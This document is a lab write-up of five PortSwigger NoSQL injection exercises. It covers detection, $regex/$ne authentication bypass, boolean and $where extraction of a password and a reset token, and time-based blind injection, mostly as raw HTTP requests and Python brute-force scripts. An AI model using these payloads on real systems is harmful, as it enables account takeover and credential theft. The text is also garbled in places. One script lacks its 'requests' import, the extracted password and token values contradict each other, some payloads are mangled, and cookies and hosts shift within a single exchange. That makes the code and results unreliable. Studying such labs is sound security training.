# NoSQL Injection  PortSwigger Web Security Academy

![NoSQL Injection](images/overview/nosql-injection.png)

﷽

## Concept

NoSQL injection is a vulnerability where attacker-controlled data is used to construct NoSQL queries without proper sanitization. Unlike SQL injection which breaks out of a string, NoSQL injection manipulates the query structure itself (the "mold") using operator objects such as `$ne`, `$regex`, `$where`, and boolean conditions like `&&` / `||`. Consequences include authentication bypass, data extraction, and arbitrary code execution via `$where`.

Prevention involves typed/parameterized queries, rejecting operator objects at the border, schema validation on user input, and avoiding string-built queries.

---

<details>
<summary>1. Detecting NoSQL injection</summary>

**Screenshots:**

![Lab open](images/01-detecting-nosql-injection/01-open.png)
![Shop - Gifts category filter](images/01-detecting-nosql-injection/02-open-gift-parameter.png)
![Burp - send /filter request to Repeater](images/01-detecting-nosql-injection/03-send-to-repeater.png)
![Repeater - test single quote (category=Gifts')](images/01-detecting-nosql-injection/04-test-single-quote.png)
![Repeater - test '+' comment (category=Gifts'+')](images/01-detecting-nosql-injection/05-test-plus-comment.png)
![Repeater - URL-encode '+' as %2b](images/01-detecting-nosql-injection/06-url-encode-plus.png)
![Repeater - false boolean condition (' && 0 && 'x)](images/01-detecting-nosql-injection/07-false-boolean-condition.png)
![Repeater - URL-encode the boolean payload](images/01-detecting-nosql-injection/08-url-encode-payload.png)
![Repeater - true boolean condition returns results](images/01-detecting-nosql-injection/09-true-boolean-condition.png)
![Repeater - always-true payload ('||1||')](images/01-detecting-nosql-injection/10-always-true-payload.png)
![Burp - open response in browser](images/01-detecting-nosql-injection/11-open-response-in-browser.png)
![Burp - copy response URL to browser](images/01-detecting-nosql-injection/12-copy-response-url.png)
![All products displayed](images/01-detecting-nosql-injection/13-completed.png)

The product category filter (`/filter?category=Gifts`) is powered by MongoDB. Testing a single quote causes a JavaScript interpreter failure:

```http
GET /filter?category=Gifts' HTTP/2
Host: 0ab8009b0320dd7de0db1c65003b00fd.web-security-academy.net
Cookie: session=0U3Ate3UDskcx6ZZKOULNSZGSPmxhILT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ab8009b0320dd7de0db1c65003b00fd.web-security-academy.net/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```

Response:

```
Command failed with error 139 (JSInterpreterFailure): SyntaxError: unterminated string literal
```

Testing `'+'` still errors. URL-encoding `+` as `%2b` restores a normal response:

```http
GET /filter?category=Gifts'%2b' HTTP/2
Host: 0ab8009b0320dd7de0db1c65003b00fd.web-security-academy.net
Cookie: session=0U3Ate3UDskcx6ZZKOULNSZGSPmxhILT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Boolean probe with false condition `&& 0 &&`:

```http
GET /filter?category=Gifts'&&0&&'x HTTP/2
Host: 0ab8009b0320dd7de0db1c65003b00fd.web-security-academy.net
Cookie: session=0U3Ate3UDskcx6ZZKOULNSZGSPmxhILT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Boolean probe with true condition `&& 1 &&` returns results:

```http
GET /filter?category=Gifts'&&1&&'x HTTP/2
Host: 0ab8009b0320dd7de0db1c65003b00fd.web-security-academy.net
Cookie: session=0U3Ate3UDskcx6ZZKOULNSZGSPmxhILT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Always-true override payload `||1||`:

```http
GET /filter?category=Gifts'||1||' HTTP/2
Host: 0ab8009b0320dd7de0db1c65003b00fd.web-security-academy.net
Cookie: session=0U3Ate3UDskcx6ZZKOULNSZGSPmxhILT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

The response displays all products, including unreleased items.

</details>

---

<details>
<summary>2. Exploiting NoSQL operator injection to bypass authentication</summary>

**Screenshots:**

![Lab open](images/02-exploiting-nosql-operator-injection-bypass-authentication/01-open.png)
![My Account - logged in as wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/02-login-as-wiener.png)
![Burp - send login request to Repeater](images/02-exploiting-nosql-operator-injection-bypass-authentication/03-send-login-to-repeater.png)
![Repeater - login response Location shows wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/04-response-location-wiener.png)
![Repeater - $regex 'w' + $ne matches wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/05-regex-w-ne-returns-wiener.png)
![Repeater - $regex 'a' returns unexpected records](images/02-exploiting-nosql-operator-injection-bypass-authentication/06-regex-a-unexpected-records.png)
![Repeater - $regex 'ad' returns administrator](images/02-exploiting-nosql-operator-injection-bypass-authentication/07-regex-ad-returns-admin.png)
![Repeater - redirect response for admin session](images/02-exploiting-nosql-operator-injection-bypass-authentication/08-response-redirect-admin.png)
![Burp - show response in browser](images/02-exploiting-nosql-operator-injection-bypass-authentication/09-open-response-in-browser.png)
![Logged in as administrator](images/02-exploiting-nosql-operator-injection-bypass-authentication/10-completed-admin-login.png)

Normal login request:

```http
POST /login HTTP/1.1
Host: 0a4a00290429daf383419b0e00ed005a.web-security-academy.net
Cookie: session=fo3TuTowwD4EkbAGPSMuaSVeVieE20
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a4a00290429daf383419b0e00ed005a.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 40
Origin: https://0a4a00290429daf383419b0e00ed005a.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
Connection: keep-alive

{"username":"wiener","password":"peter"}
```

Response:

```
HTTP/2 302 Found
Location: /my-account?id=wiener
Set-Cookie: session=i807VUWeWustRCKIPEq46LthhSINZnJt; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

Injecting operator objects into the JSON body:

```http
POST /login HTTP/2
Host: 0a73003a044cc64c8a30178200a700d1.web-security-academy.net
Cookie: session=fo3TuTowwO4EkbAGPSMuaSVeViejE20
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a4a00290420dat383419b0e00ed005a.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 49
Origin: https://0a4a00290420dat383419b0e00ed005a.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{"username":{"$regex":"w"},"password":{"$ne":""}}
```

Response:

```
HTTP/2 302 Found
Location: /my-account?id=wiener
```

Testing `$regex` with `a` returns unexpected records (Query returned unexpected number of records):

```http
POST /login HTTP/2
Host: 0a73003a044cc64c8a30178200a700d1.web-security-academy.net
Cookie: session=fo3TuTowwO4EkbAGPSMuaSVeViejE20
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a4a00290420dat383419b0e00ed005a.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 49
Origin: https://0a4a00290420dat383419b0e00ed005a.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{"username":{"$regex":"a"},"password":{"$ne":""}}
```

Testing `$regex` with `ad` returns administrator:

```http
POST /login HTTP/2
Host: 0a73003a044cc64c8a30178200a700d1.web-security-academy.net
Cookie: session=fo3TuTowwO4EkbAGPSMuaSVeViejE20
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a4a00290420dat383419b0e00ed005a.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 50
Origin: https://0a4a00290420dat383419b0e00ed005a.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{"username":{"$regex":"ad"},"password":{"$ne":""}}
```

Response:

```
HTTP/2 302 Found
Location: /my-account?id=adminobtmgyqt
Set-Cookie: session=AadcullvuzhMzL1uRLErGOcBoUizcegT; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

The application is now logged in as the administrator user.

</details>

---

<details>
<summary>3. Exploiting NoSQL injection to extract data</summary>

**Screenshots:**

![Lab open](images/03-exploiting-nosql-injection-extract-data/01-open.png)
![My Account - logged in as wiener](images/03-exploiting-nosql-injection-extract-data/02-login-wiener-my-account.png)
![Burp - user lookup request for wiener](images/03-exploiting-nosql-injection-extract-data/03-user-lookup-wiener-request.png)
![Repeater - lookup administrator returns user details](images/03-exploiting-nosql-injection-extract-data/04-lookup-administrator-response.png)
![Repeater - single quote causes error](images/03-exploiting-nosql-injection-extract-data/05-single-quote-error.png)
![Repeater - URL-encoded '+' restores valid response](images/03-exploiting-nosql-injection-extract-data/06-url-encoded-plus-bypass.png)
![Repeater - false boolean condition returns no user](images/03-exploiting-nosql-injection-extract-data/07-false-boolean-condition.png)
![Repeater - true boolean condition returns administrator](images/03-exploiting-nosql-injection-extract-data/08-true-boolean-condition.png)
![Repeater - test password length > 1](images/03-exploiting-nosql-injection-extract-data/09-password-length-greater-than-1.png)
![Intruder - Sniper setup for password length](images/03-exploiting-nosql-injection-extract-data/10-intruder-password-length-setup.png)
![Intruder - password length results](images/03-exploiting-nosql-injection-extract-data/11-intruder-password-length-results.png)
![Intruder - password length match response](images/03-exploiting-nosql-injection-extract-data/12-password-length-match-response.png)
![Intruder - password length no-match response](images/03-exploiting-nosql-injection-extract-data/13-password-length-no-match-response.png)
![Repeater - test password character at index 0](images/03-exploiting-nosql-injection-extract-data/14-test-password-char-index-0.png)
![Intruder - Cluster bomb positions](images/03-exploiting-nosql-injection-extract-data/15-cluster-bomb-positions.png)
![Intruder - Cluster bomb charset payload](images/03-exploiting-nosql-injection-extract-data/16-cluster-bomb-charset-payload.png)
![Intruder - select Cluster bomb attack type](images/03-exploiting-nosql-injection-extract-data/17-select-cluster-bomb-attack.png)
![Python - extraction script (part 1)](images/03-exploiting-nosql-injection-extract-data/18-python-extraction-script.png)
![Python - extraction script (part 2)](images/03-exploiting-nosql-injection-extract-data/19-python-extraction-script-part-2.png)
![Python - script output extracts password](images/03-exploiting-nosql-injection-extract-data/20-python-script-output-password.png)
![Intruder - character extraction results](images/03-exploiting-nosql-injection-extract-data/21-intruder-char-extraction-results.png)
![Login - as administrator](images/03-exploiting-nosql-injection-extract-data/22-login-as-administrator.png)
![Logged in as administrator](images/03-exploiting-nosql-injection-extract-data/23-completed-administrator.png)

Normal lookup:

```http
GET /user/lookup?user=administrator HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=jVLFPXami sFk1ta2aucc9ZHObRcHyxYw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0aa3005c03c734b880a20d92003c00a6.web-security-academy.net/my-account?id=wiener
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=4
Te: trailers
```

Response:

```json
{
  "username": "administrator",
  "email": "admin@normal-user.net",
  "role": "administrator"
}
```

Single quote causes an error:

```http
GET /user/lookup?user=administrator' HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=jVLFPXami sFk1ta2aucc9ZHObRcHyxYw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Response:

```
Command failed with error 139 (JSInterpreterFailure): SyntaxError: unterminated string literal
```

URL-encoding `+` as `%2b` restores a valid response:

```http
GET /user/lookup?user=administrator'%2b' HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=jVLFPXami sFk1ta2aucc9ZHObRcHyxYw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

False boolean condition (`this.password.length > 1`):

```http
GET /user/lookup?user=administrator'+%26%26+this.password.length>+1+||+'a'=='b HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=jVLFPXami sFk1ta2aucc9ZHObRcHyxYw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Response:

```json
{"message":"Could not find user"}
```

True boolean condition returns administrator details:

```http
GET /user/lookup?user=administrator'+%26%26+'2!sad%ad'2 HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=jVLFPXami sFk1ta2aucc9ZHObRcHyxYw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Response:

```json
{
  "username": "administrator",
  "email": "admin@normal-user.net",
  "role": "administrator"
}
```

Password length probe (Intruder Sniper, numeric payloads 1–10):

```http
GET /user/lookup?user=administrator'+%26%26+this.password.length>+8+||+'a'==sad'ad'b HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=jVLFPXami sFk1ta2aucc9ZHObRcHyxYw
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Match response (length 209 bytes → administrator details found):

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 96

{
  "username": "administrator",
  "email": "admin@normal-user.net",
  "role": "administrator"
}
```

No-match response (length 151 bytes → "Could not find user"):

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 38

{"message":"Could not find user"}
```

Password character probe at index 0:

```http
GET /user/lookup?user=administrator'+%26%26+this.password[0]%3d%3d'w+||+'a'=='b HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=Fi366QGOq8168ec11A8dDonyBWZEpC4a
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0aa3005c03c734b880a20d92003c00a6.web-security-academy.net/my-account?id=wiener
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=4
Te: trailers
```

Cluster bomb positions (password index 0–7) with charset payload (a–z, 0–9):

```http
GET /user/lookup?user=administrator'+%26%26+this.password[$0§]%3d%3d'$1§'+||+'a'=='b HTTP/2
Host: 0aa3005c03c734b880a20d92003c00a6.web-security-academy.net
Cookie: session=Fi366QGOq8168ec11A8dDonyBWZEpC4a
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
```

Extraction script:

```python
import string
import urllib.parse

URL = "https://0aa3005c03c734b880a20d92003c00a6.web-security-academy.net/user/lookup"

COOKIES = {
    "session": "Fi366QGOq8168ec11A8dDonyBWZEpC4a"
}

HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Accept": "*/*"
}

CHARSET = string.ascii_lowercase + string.digits

def check(payload):
    response = requests.get(
        URL,
        params={"user": payload},
        cookies=COOKIES,
        headers=HEADERS
    )
    return response.status_code == 200 and "administrator" in response.text

def extract_password():
    password = ""

    for length in range(1, 65):
        payload = f"administrator' && this.password.length == {length} || 'a'=='b"

        if check(payload):
            print(f"[+] Password length: {length}")
            break
    else:
        print("[-] Password length not found")
        return

    for index in range(length):
        for char in CHARSET:
            payload = (
                f"administrator' && "
                f"this.password[{index}] == '{char}' || 'a'=='b"
            )

            if check(payload):
                password += char
                print(f"[+] {index}: {char} | {password}")
                break
        else:
            print(f"[-] Character at index {index} not found")
            return

    print(f"\n[+] Password: {password}")

if __name__ == "__main__":
    extract_password()
```

Script output:

```
Password Length: 8
0: w
1: wl
2: win
3: winp
4: winpg
5: winpgp
6: wlnpgph
7: wlnpgphm

Password: wlnpqphm
```

The administrator password is `wlnpqphm`.

</details>

---

<details>
<summary>4. Exploiting NoSQL operator injection to extract unknown fields</summary>

**Screenshots:**

![Lab open](images/04-exploiting-nosql-operator-injection-unknown-fields/01-open.png)
![Burp - send carlos login to Repeater](images/04-exploiting-nosql-operator-injection-unknown-fields/02-send-login-carlos-repeater.png)
![Repeater - $where false → invalid credentials](images/04-exploiting-nosql-operator-injection-unknown-fields/03-where-false-invalid-credentials.png)
![Repeater - $where true → account locked](images/04-exploiting-nosql-operator-injection-unknown-fields/04-where-true-account-locked.png)
![Forgot password - submit carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/05-forgot-password-carlos.png)
![Password reset - email confirmation](images/04-exploiting-nosql-operator-injection-unknown-fields/06-reset-email-confirmation.png)
![Python - enumerate keys, extract changePwd token](images/04-exploiting-nosql-operator-injection-unknown-fields/07-enumerate-keys-extract-changepwd-token.png)
![Burp - use changePwd token in forgot-password](images/04-exploiting-nosql-operator-injection-unknown-fields/08-use-changepwd-token-forgot-password.png)
![Set new password - carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/09-set-new-password-carlos.png)
![Login - carlos with new password](images/04-exploiting-nosql-operator-injection-unknown-fields/10-login-carlos-new-password.png)
![Logged in as carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/11-completed-carlos.png)

Normal login as carlos:

```http
POST /login HTTP/1.1
Host: 0a15008a04a7e85680728a1d00400087.web-security-academy.net
Cookie: session=Jdhkvf2nzasPiGugmbSkaPBEsZjuS5Vj
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 44
Origin: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
Connection: keep-alive

{"username":"carlos","password":"carlospass"}
```

Injecting `$where` with `"0"`:

```http
POST /login HTTP/2
Host: 0a15008a04a7e85680728a1d00400087.web-security-academy.net
Cookie: session=Jdhkvf2nzasPiGugmbSkaPBEsZjuS5Vj
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 61
Origin: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{
  "username":"carlos",
  "password":{"$ne":"test"},
  "$where":"0"
}
```

Response: "Invalid username or password".

Injecting `$where` with `"1"`:

```http
POST /login HTTP/2
Host: 0a15008a04a7e85680728a1d00400087.web-security-academy.net
Cookie: session=Jdhkvf2nzasPiGugmbSkaPBEsZjuS5Vj
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 61
Origin: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{
  "username":"carlos",
  "password":{"$ne":"test"},
  "$where":"1"
}
```

Response: "Account locked: please reset your password".

Python script to enumerate keys:

```python
#!/usr/bin/env python3
import re
import string
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = "https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/login"
COOKIE = {"session": "Jdhkvf2nza8PiGWgmb9kaPBEsZju55Vj"}
CHARSET = string.ascii_letters + string.digits + "_-"

def is_true(r):
    if r.status_code in (301, 302, 303, 307, 308):
        return True
    return "invalid username or password" not in r.text.lower()

s = requests.Session()
s.verify = False
s.headers.update({"Content-Type": "application/json"})
s.cookies.update(COOKIE)

for idx in range(6):
    name = ""
    for pos in range(30):
        hit = None
        for ch in CHARSET:
            payload = {
                "username": "carlos",
                "password": {"$ne": "test"},
                "$where": f"Object.keys(this)[{idx}].match('^.{{{pos}}}{re.escape(ch)}.*')",
            }
            if is_true(s.post(URL, json=payload, allow_redirects=False, timeout=10)):
                hit = ch
                name += ch
                print(f"\rkey[{idx}] = {name}", end="", flush=True)
                break
        if not hit:
            break
    print(f"\rkey[{idx}] = {name or '-'}")
```

Key enumeration output:

```
key[0] = _id
key[1] = username
key[2] = password
key[3] = email
key[4] = changePwd
key[5] = aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
```

Python script to extract the changePwd token:

```python
#!/usr/bin/env python3
import re
import string
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

URL = "https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/login"
COOKIE = {"session": "Jdhkvf2nza8PiGWgmb9kaPBEsZju55Vj"}
FIELD = "changePwd"
CHARSET = string.ascii_letters + string.digits

def is_true(r):
    if r.status_code in (301, 302, 303, 307, 308):
        return True
    return "invalid username or password" not in r.text.lower()

s = requests.Session()
s.verify = False
s.headers.update({"Content-Type": "application/json"})
s.cookies.update(COOKIE)

# length
length = None
for i in range(1, 51):
    payload = {
        "username": "carlos",
        "password": {"$ne": "test"},
        "$where": f"this.{FIELD}.match('^.{{{i}}}$')",
    }
    if is_true(s.post(URL, json=payload, allow_redirects=False, timeout=10)):
        length = i
        break
print(f"length = {length}")

if not length:
    exit(1)

# value
val = ""
for pos in range(length):
    for ch in CHARSET:
        payload = {
            "username": "carlos",
            "password": {"$ne": "test"},
            "$where": f"this.{FIELD}.match('^.{{{pos}}}{re.escape(ch)}.*')",
        }
        if is_true(s.post(URL, json=payload, allow_redirects=False, timeout=10)):
            val += ch
            print(f"\r{FIELD} = {val}", end="", flush=True)
            break
    else:
        val += "?"
print(f"\n{FIELD} = {val}")
```

Token extraction output:

```
length = 16
changePwd = c878182cO4b6387F
```

Using the token in the forgot-password endpoint:

```http
GET /forgot-password?changePwd=c878182c04b6387f HTTP/2
Host: 0a15008a04a7e85680728a1d00400087.web-security-academy.net
Cookie: session=Jdhkvf2nzasPiGugmbSkaPBEsZjuS5Vj
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/Login
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0
Te: trailers
```

After setting a new password, logging in as carlos succeeds.

</details>

---

<details>
<summary>5. NoSQL injection - time-based</summary>

**Screenshots:**

![Time-based test - wait response sleep 5000](images/05-time-based/01-wait-response-sleep-5000.png)
![Response delay - 5184ms](images/05-time-based/02-response-delay-5184ms.png)

The lab has a blind NoSQL injection vulnerability where neither content nor status codes change, so response time is used as a boolean oracle.

Time-based injection payload:

```http
POST /login HTTP/2
Host: 0a15008a04a7e85680728a1d00400087.web-security-academy.net
Cookie: session=Jdhkvf2nzasPiGugmbSkaPBEsZjuS5Vj
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net/Login
Content-Type: application/json
Content-Length: 71
Origin: https://0a15008a04a7e85680728a1d00400087.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

{
  "username": "carlos",
  "password": {
    "$ne": "test"
  },
  "$where": "sleep(5000)"
}
```

Response delay is approximately 5184ms, confirming blind injection through timing alone.

</details>
